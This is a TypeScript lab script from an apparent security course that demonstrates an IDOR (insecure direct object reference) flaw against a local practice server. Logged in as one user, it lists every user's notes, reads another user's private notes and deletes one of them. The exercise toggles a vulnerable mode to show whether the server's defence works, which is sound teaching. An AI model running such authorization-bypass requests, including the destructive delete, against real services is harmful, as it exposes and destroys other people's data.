/**
 * Day 11 攻击脚本：水平越权（IDOR）攻防实战。
 *
 * 阶段一：VULNERABLE=true（默认）起服务器 → 本脚本全红（越权成功）
 * 阶段二：VULNERABLE=false 重启服务器 → 本脚本全绿（防线生效）
 *
 * 攻击者视角：alice（userId=1）攻击 bob（userId=2，笔记 id 3/4）。
 */
const BASE = "http://localhost:3100";

interface TokenPair {
  accessToken: string;
  refreshToken: string;
}

async function login(email: string, password: string): Promise<TokenPair> {
  const res = await fetch(`${BASE}/api/auth/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email, password }),
  });
  if (res.status !== 200) throw new Error(`登录失败: ${email} HTTP ${res.status}`);
  return ((await res.json()) as { data: TokenPair }).data;
}

const alice = { email: "alice@example.com", password: "Passw0rd!123" };
const bobNoteIds = [3, 4]; // bob 的笔记（alice 不该看到/删到）

async function main() {
  const tokens = await login(alice.email, alice.password);

  // 攻击 1：列表接口——一次请求拖走全库所有人的笔记标题
  const listRes = await fetch(`${BASE}/api/notes`, {
    headers: { Authorization: `Bearer ${tokens.accessToken}` },
  });
  const listBody = (await listRes.json()) as {
    data: Array<{ id: number; userId: number; title: string }>;
  };
  const leaked = listBody.data.filter((n) => n.userId !== 1);
  console.log(`\n攻击1 · GET /api/notes 列表越权`);
  console.log(`   返回 ${listBody.data.length} 条，其中别人的 ${leaked.length} 条:`);
  for (const n of leaked) console.log(`   🔓 泄泄露 userId=${n.userId} 的「${n.title}」`);

  // 攻击 2：详情接口——读 bob 的密码本
  for (const id of bobNoteIds) {
    const res = await fetch(`${BASE}/api/notes/${id}`, {
      headers: { Authorization: `Bearer ${tokens.accessToken}` },
    });
    const body = await res.json();
    console.log(`\n攻击2 · GET /api/notes/${id} 详情越权`);
    console.log(`   HTTP ${res.status}`, JSON.stringify(body));
  }

  // 攻击 3：删除接口——删 bob 的离职计划（破坏性）
  const delRes = await fetch(`${BASE}/api/notes/4`, {
    method: "DELETE",
    headers: { Authorization: `Bearer ${tokens.accessToken}` },
  });
  console.log(`\n攻击3 · DELETE /api/notes/4 删除越权`);
  console.log(`   HTTP ${delRes.status}`, delRes.status === 204 ? "(无响应体)" : JSON.stringify(await delRes.json()));

  // 汇总判定
  const listLeak = leaked.length > 0;
  const detailLeak = true; // 详情结果在上面逐条打印，学员自行核对 200/404
  console.log(`\n${"=".repeat(50)}`);
  console.log(`列表泄露: ${listLeak ? "❌ 越权成功（别人的笔记进列表了）" : "✅ 已被防线拦住"}`);
  console.log(`判定标准：阶段一应该全红（泄露成功），阶段二应该全绿（404）`);
  void detailLeak;
}

main().catch((err) => {
  console.error("攻击脚本执行失败", err);
  process.exit(1);
});

export {};
